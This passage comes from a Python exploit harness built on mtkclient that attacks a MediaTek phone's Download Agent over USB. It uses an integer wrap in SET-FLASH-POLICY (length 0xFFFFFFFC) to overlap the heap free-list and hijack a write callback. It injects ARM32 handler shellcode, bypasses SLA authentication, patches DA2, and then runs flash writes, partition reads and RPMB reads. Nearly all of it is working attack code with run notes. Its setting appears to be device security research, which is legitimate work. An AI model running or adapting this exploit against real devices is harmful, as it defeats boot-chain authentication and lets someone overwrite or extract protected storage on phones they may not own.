              b'</info></arg></da>')
        hr = xml.send_command(xm + b"\x00")
        _msg(f"[l1] round2[cpy7]: SET-HOST-INFO raw NUL-free body ({len(body)} B) -> {hr!r}")
    elif any(k in getattr(args, "handler_file", "") for k in ("patchcpy4", "patchcpy5", "patchcpy6", "patchcpy9", "patchcpy10", "patchcpy11")) \
            or any(k in getattr(args, "handler_file", "") for k in ("patchcpy7", "patchcpy9", "patchcpy10")):
        # hostinfo text = ASCII nibble pairs ('A'+nibble) of the 52 B handler
        body = open(os.path.join(ROOT, "brom_da_test/handler_x_hex.txt"), "rb").read()
        xm = (b'<?xml version="1.0" encoding="utf-8"?><da><version>1.0</version>'
              b'<command>CMD:SET-HOST-INFO</command><arg><info>' + body +
              b'</info></arg></da>')
        hr = xml.send_command(xm + b"\x00")
        _msg(f"[l1] round2[cpy4]: SET-HOST-INFO ASCII hex ({len(body)} chars) -> {hr!r}")
    elif "patchcpy3" in getattr(args, "handler_file", ""):
        # hostinfo text = handler_x_text.bin (the 52 B handler + 0x40 per byte)
        body = open(os.path.join(ROOT, "brom_da_test/handler_x_text.bin"), "rb").read()
        xm = (b'<?xml version="1.0" encoding="utf-8"?><da><version>1.0</version>'
              b'<command>CMD:SET-HOST-INFO</command><arg><info>' + body +
              b'</info></arg></da>')
        hr = xml.send_command(xm + b"\x00")
        _msg(f"[l1] round2[cpy3]: SET-HOST-INFO shifted text ({len(body)} B) -> {hr!r}")
    elif "patchcpy2" in getattr(args, "handler_file", ""):
        # raw-bytes CMD:SET-HOST-INFO carrying the NUL-free 80 B handler body
        body = open(os.path.join(ROOT, "brom_da_test/handler_nulfree.bin"), "rb").read()
        assert len(body) == 0x50 and b"\x00" not in body
        xm = (b'<?xml version="1.0" encoding="utf-8"?><da><version>1.0</version>'
              b'<command>CMD:SET-HOST-INFO</command><arg><info>' + body +
              b'</info></arg></da>')
        # xsend() only appends the NUL terminator to str payloads - a bytes
        # command must carry it here or the DA's XML parser sees no end.
        hr = xml.send_command(xm + b"\x00")
        _msg(f"[l1] round2[cpy2]: SET-HOST-INFO raw handler body ({len(body)} B) -> {hr!r}")
    elif "patchcpy" in getattr(args, "handler_file", ""):
        # fill the DA's hostinfo buffer ([0x4006ca74]) with a 72 char ASCII
        # marker first: the stock CMD:SET-HOST-INFO handler does
        # memcpy([0x4006ca74], hostinfo, 0x7f)
        marker = ("0123456789ABCDEF" * 5)[:72]
        try:
            hr = xml.send_command(xml.cmd.cmd_set_host_info(hostinfo=marker))
            _msg(f"[l1] round2[cpy]: SET-HOST-INFO marker -> {hr!r}")
        except Exception as e:  # noqa: BLE001
            _msg(f"[l1] round2[cpy]: SET-HOST-INFO failed: {type(e).__name__}: {e}")
    result = xml.send_command(
        xml.cmd.cmd_security_set_flash_policy(host_offset=0x8000000, length=int(os.environ.get("L1_FP_LEN", "0x100"), 0)))
    if type(result).__name__ != "DwnFile":
        _msg(f"[l1] round2: no DwnFile: {result!r}")
        return False
    # The fake wrap (0xFFFFFFFC) is what ARMS the hijack: the engine allocates
    # calloc(len + 4) -> wraps to 0 -> a 0xC chunk that overlaps the free-list
    # head H (0x400674e0) -> the downloaded payload becomes the hijacked write
    # callback.  With the real length the allocation is normal: no hijack, the
    # stub never runs (run 33: the sticky stub changed nothing).
    # The loop is then ended by a "ZZZZ" text frame (the engine's error path),
    # exactly like the round-1 hijack.
    r2len = fake_len
    xml.ack_value(r2len)
    resp = xml.get_response()
    _msg(f"[l1] round2: OK@{hex(r2len)} -> {resp!r}")
    if "OK" not in resp:
        return False
    xml.ack_value(0)
    _msg(f"[l1] round2: chunk pre-ack -> {_bounded(xml.get_response, 5.0)}")
    xml.xsend(data=payload)
    _msg(f"[l1] round2: chunk sent; DA -> {_bounded(xml.get_response, 5.0)}")
    if PATCHFIX:
        ok2 = _round2_fix(xml, handler_code)
        r3f = os.environ.get("L1_ROUND3_FILE")
        if ok2 and r3f:
            # one or several round-3 payloads, comma separated: each is its own
            # hijack round (SET-FLASH-POLICY wrap + chunk + ZZZZ + ERR + ack +
            # CMD:START) in the same session (patchcpy29 copies 4 B per round)
            ok3 = True
            for path in r3f.split(","):
                path = path.strip()
                if not path:
                    continue
                if not os.path.isabs(path):
                    path = os.path.join(ROOT, path)   # cwd is MTK_DIR by now
                try:
                    r3p = open(path, "rb").read()
                    ok3 = _hijack_round3(xml, fake_len, r3p)
                    _msg(f"[l1] round3[{os.path.basename(path)}] -> {ok3}")
                except Exception as e:  # noqa: BLE001
                    ok3 = False
                    _msg(f"[l1] round3[{os.path.basename(path)}] failed: "
                         f"{type(e).__name__}: {e}")
                if not ok3:
                    break
            if ok3 and os.environ.get("L1_HEAPBAIT"):
                try:
                    okh = _heapbait_stage(xml, args)
                except Exception as e:  # noqa: BLE001
                    okh = False
                    _msg(f"[l1] heapbait failed: {type(e).__name__}: {e}")
                _msg(f"[l1] heapbait -> {okh}")
                return False   # stop mtkclient's flow here (the DA state is ours)
            if ok3 and getattr(args, "da1boot", False):
                try:
                    okb = _da1boot_exchange(xml, args)
                except Exception as e:  # noqa: BLE001
                    okb = False
                    _msg(f"[l1] da1boot failed: {type(e).__name__}: {e}")
                _msg(f"[l1] da1boot -> {okb}")
                if okb:
                    DA1BOOT["booted"] = True
                else:
                    return False
        return ok2
    time.sleep(0.05)
    hdr = struct.pack("<III", 0xFEEEEEEF, 1, 4)
    xml.usbwrite(hdr)
    xml.usbwrite(b"ZZZZ")
    # the stub's [sb] read callback reads a host *frame* (12 B header + payload)
    xml.usbwrite(struct.pack("<III", 0xFEEEEEEF, 1, len(handler_code)))
    xml.usbwrite(handler_code)
    _msg("[l1] round2: sent ZZZZ frame + handler frame")
    time.sleep(0.05)
    for i in range(20):
        st, v = _bval(xml.get_response, 5.0)
        sv = str(v)
        _msg(f"[l1] round2 read {i}: {st} {sv[:200]!r}")
        if st != "ok":
            continue
        if sv.strip() == "ERR":
            # the 4-byte ERR is only the SET-FLASH-POLICY engine's error write,
            # not a CMD:END; the dispatcher's own CMD:END follows and only its
            # reply read (0x4000a69c, max 0x40) wants a frame.  Do not reply yet.
            _msg("[l1] round2: ERR (engine error write; no reply, wait CMD:END)")
            continue
        if "CMD:END" in sv:
            # answer the dispatcher's CMD:END reply read (max 0x40) with a plain
            # "OK" frame (payload length 4 <= 0x40)
            xml.ack()
            _msg("[l1] round2: acked CMD:END (OK frame) -> wait CMD:START")
            continue
        if "CMD:PROGRESS-REPORT" in sv:
            xml.ack()
            _msg("[l1] round2: acked CMD:PROGRESS-REPORT")
            continue
        if "CMD:START" in sv:
            xml.ack()
            _msg("[l1] round2: acked CMD:START -> done")
            return True
        xml.ack()
        _msg(f"[l1] round2: acked other frame {sv[:60]!r}")
    return False


def main():
    global ARGS
    ap = argparse.ArgumentParser()
    ap.add_argument("--len", type=lambda x: int(x, 0), default=0xFFFFFFFC,
                    help="value the host claims in OK@<len> (default 0xFFFFFFFC -> wraps to 0)")
    ap.add_argument("--chunk", type=lambda x: int(x, 0), default=0x200000,
                    help="payload size of each chunk frame (default 0x200000)")
    ap.add_argument("--chunks", type=int, default=1, help="number of chunk frames to send")
    ap.add_argument("--fill", type=lambda x: int(x, 0), default=0x41,
                    help="fill byte for the payload (default 0x41 'A')")
    ap.add_argument("--chunk-file", default="",
                    help="raw bytes for the first chunk frame (e.g. a crafted free-list node)")
    ap.add_argument("--hijack", action="store_true",
                    help="after the chunk: 'ZZZZ' ack -> ERR -> free -> hijack -> follow the "
                         "dispatcher protocol and send one pre-SLA probe command")
    ap.add_argument("--probe", choices=("notify", "dev-info", "get-da-info", "hw-info"),
                    default="notify",
                    help="command sent after CMD:START (notify = CMD:NOTIFY-INIT-HW, pre-SLA, "
                         "default; dev-info = CMD:SECURITY-GET-DEV-FW-INFO; get-da-info = "
                         "CMD:GET-DA-INFO, post-SLA, not registered)")
    ap.add_argument("--skip-hw", action="store_true",
                    help="with --cont: do not send CMD:GET-HW-INFO (its handler leaves the DA "
                         "silent); return True immediately so printgpt runs")
    ap.add_argument("--emmc-fn", default="",
                    help="send CMD:EMMC-CONTROL with this <function> (e.g. GET-RPMB-STATUS) "
                         "from the harness after the register stub")
    ap.add_argument("--seq", action="store_true",
                    help="send CMD:GET-HW-INFO (upload driven to completion) then CMD:GET-DA-INFO "
                         "from the harness (register stub + ack-err) to reproduce the GET-HW-INFO death")
    ap.add_argument("--multi", type=int, default=0,
                    help="send N post-SLA CMD:GET-DA-INFO commands in a row from the harness "
                         "(register stub + ack-err) to test whether the DA survives a second command")
    ap.add_argument("--cont", action="store_true",
                    help="register stub: after acking CMD:START return True from the patched "
                         "handle_sla so mtkclient's own flow (get_hw_info, reinit, printgpt) runs "
                         "with the 23 post-SLA commands registered")
    ap.add_argument("--ack-err", action="store_true",
                    help="send the CMD:END ack right after the ERR frame (the register/tail-call "
                         "stub does not send CMD:END itself)")
    ap.add_argument("--bypass", action="store_true",
                    help="stub patched 0x40007cf0: after the hijack run a 2nd SET-FLASH-POLICY "
                         "(normal 0x100 upload) so the patched handler forces the SLA verify "
                         "to 0 -> FUN_4000170c registers the 23 post-SLA commands; then send "
                         "GET-DA-INFO")
    ap.add_argument("--write", default="",
                    help="with --cont: run `mtk.py w <partition> <file>` (FLASH WRITE) instead of printgpt")
    ap.add_argument("--write-file", default="", help="file to write for --write")
    ap.add_argument("--read", default="",
                    help="with --cont: run `mtk.py r <partition> <file>` instead of printgpt "
                         "(e.g. --read devinfo)")
    ap.add_argument("--read-out", default="", help="output file for --read (default brom_da_test/readouts/<part>.bin)")
    ap.add_argument("--read-offset", default="", help="--offset for --read (hex or dec string)")
    ap.add_argument("--read-length", default="", help="--length for --read (hex or dec string)")
    ap.add_argument("--bad-header", action="store_true",
                    help="send a garbage envelope after the chunks (DA went silent on it)")
    ap.add_argument("--da-patch", action="store_true",
                    help="set daloader.patch = True before upload_da so DA2 is patched "
                         "(hash binding + CMD:CUSTOM) and DA1's hash is fixed for the XML extension")
    ap.add_argument("--patch-da2-only", action="store_true",
                    help="like --da-patch but keeps DA1 byte-identical (its DAA RSA signature "
                         "stays valid) and patches DA2 only")
    ap.add_argument("--da1boot", action="store_true",
                    help="with --handler-patch/--cont: after the round-3 series send a BOOT-TO "
                         "xml as CMD:SET-HOST-INFO and serve the DA1 host-file exchange with "
                         "--da2-file (hash-slot route: slot 0x269628 + da1boot stub + DA_BR_custom)")
    ap.add_argument("--da2-file", default="brom_da_test/DA_BR_custom.bin",
                    help="patched DA2 image served by --da1boot (DA2 part at file 0x69814)")
    ap.add_argument("--handler-patch", action="store_true",
                    help="with --cont: after the register stub, run a 2nd SET-FLASH-POLICY wrap "
                         "round whose patch stub reads the 72-byte CMD:CUSTOM handler body "
                         "into 0x400023c8, then let mtkclient send patch()'s CMD:CUSTOM")
    ap.add_argument("--handler-file",
                    default="brom_da_test/l1_stub8_patch_payload.bin",
                    help="64 B patch stub payload for --handler-patch")
    ap.add_argument("--handler-hex", default=(
                    "704c2de910b08de20080a0e100000fe3000846e30410a0e3002098e532ff2fe1"
                    "00000fe3000846e3000000e3000846e3002098e532ff2fe1000000e3000846e3"
                    "30ff2fe1708cbde8"),
                    help="72 B CMD:CUSTOM handler body (v6.py patch_custom_command, ARM32)")
    ap.add_argument("--rpmb-r", default="",
                    help="with --cont: run `mtk.py da rpmb r <file>` (read-only RPMB backup) "
                         "after DA2 loads with the XML extension")
    ap.add_argument("--rpmb-sector", type=int, default=0, help="--sector for --rpmb-r (default 0)")
    ap.add_argument("--rpmb-sectors", type=int, default=512,
                    help="--sectors for --rpmb-r (default 512 = 128 KiB)")
    ap.add_argument("--loader", default=DA_OCT)
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()
    # run_l1.sh passes env vars through only: L1_DA1BOOT=1 -> --da1boot,
    # L1_DA2_FILE=<path> -> --da2-file (hash-slot route)
    if os.environ.get("L1_DA1BOOT"):
        args.da1boot = True
    if os.environ.get("L1_DA2_FILE"):
        args.da2_file = os.environ["L1_DA2_FILE"]
    if os.environ.get("L1_RPMB_R"):
        args.rpmb_r = os.environ["L1_RPMB_R"]
        if os.environ.get("L1_RPMB_SECTOR"):
            args.rpmb_sector = int(os.environ["L1_RPMB_SECTOR"], 0)
        if os.environ.get("L1_RPMB_SECTORS"):
            args.rpmb_sectors = int(os.environ["L1_RPMB_SECTORS"], 0)
    if os.environ.get("L1_READ"):
        args.read = os.environ["L1_READ"]
        if os.environ.get("L1_READ_OUT"):
            args.read_out = os.environ["L1_READ_OUT"]
        if os.environ.get("L1_READ_OFFSET"):
            args.read_offset = os.environ["L1_READ_OFFSET"]
        if os.environ.get("L1_READ_LENGTH"):
            args.read_length = os.environ["L1_READ_LENGTH"]
    if os.environ.get("L1_WRITE"):
        args.write = os.environ["L1_WRITE"]
        if os.environ.get("L1_WRITE_FILE"):
            args.write_file = os.path.abspath(os.environ["L1_WRITE_FILE"])
    if args.chunk_file:
        args.chunk_file = os.path.abspath(args.chunk_file)
    ARGS = args
    _msg(f"[l1] run: len={hex(args.len)} chunk={hex(args.chunk)} chunks={args.chunks} "
         f"fill={hex(args.fill)}")
    if args.dry_run:
        print(f"would run: mtk.py printgpt --skipwdt --loader {args.loader}")
        return 0
    if os.path.exists(L1_LOG):
        pass
    patch_sla(args)
    os.chdir(MTK_DIR)
    import importlib.util
    if args.write:
        # mtk.py w <partition> <file> (flash write!)
        sys.argv = ["mtk.py", "w", args.write, args.write_file, "--skipwdt",
                    "--loader", args.loader, "--auth", AUTH_OCT]
        _msg(f"[l1] mtk argv: {' '.join(sys.argv)}")
    elif args.read:
        # mtk.py r <partition> <file> [--offset N] [--length N]  (read-only)
        out = args.read_out or os.path.join(
            ROOT, "brom_da_test", "readouts", args.read.replace(",", "_") + ".bin")
        os.makedirs(os.path.dirname(out), exist_ok=True)
        sys.argv = ["mtk.py", "r", args.read, out, "--skipwdt", "--loader", args.loader,
                    "--auth", AUTH_OCT]
        if args.read_offset:
            sys.argv += ["--offset", args.read_offset]
        if args.read_length:
            sys.argv += ["--length", args.read_length]
        _msg(f"[l1] mtk argv: {' '.join(sys.argv)}")
    elif args.rpmb_r:
        # mtk.py da rpmb r <file> --sector N --sectors N  (read-only)
        out = args.rpmb_r if os.path.isabs(args.rpmb_r) else os.path.join(ROOT, args.rpmb_r)
        os.makedirs(os.path.dirname(out), exist_ok=True)
        # every subparser has parents=[base], so a global option given before `da`
        # is overwritten by the subparser's False default: put them after `rpmb`
        # (`r` itself has no parents, so it leaves them alone)
        sys.argv = ["mtk.py", "da", "rpmb", "--skipwdt", "--loader", args.loader,
                    "--auth", AUTH_OCT, "r", out, "--sector", str(args.rpmb_sector),
                    "--sectors", str(args.rpmb_sectors)]
        _msg(f"[l1] mtk argv: {' '.join(sys.argv)}")
    else:
        sys.argv = ["mtk.py", "printgpt", "--skipwdt", "--loader", args.loader,
                    "--auth", AUTH_OCT]
    if os.environ.get("L1_DA_LOG"):
        # DA log over USB: the DA then sends DT_MESSAGE frames (16 B header +
        # priority + text) that the host's xread appends to config.uartlog
        lvl = os.environ.get("L1_DA_LOG", "1")
        sys.argv += ["--uartloglevel", lvl, "--logchannel", "BOTH"]
        _msg(f"[l1] DA log: uartloglevel={lvl} logchannel=BOTH")
    spec = importlib.util.spec_from_file_location("mtkcli", os.path.join(MTK_DIR, "mtk.py"))
    mtkcli = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mtkcli)
    return mtkcli.main()


if __name__ == "__main__":
    sys.exit(main())
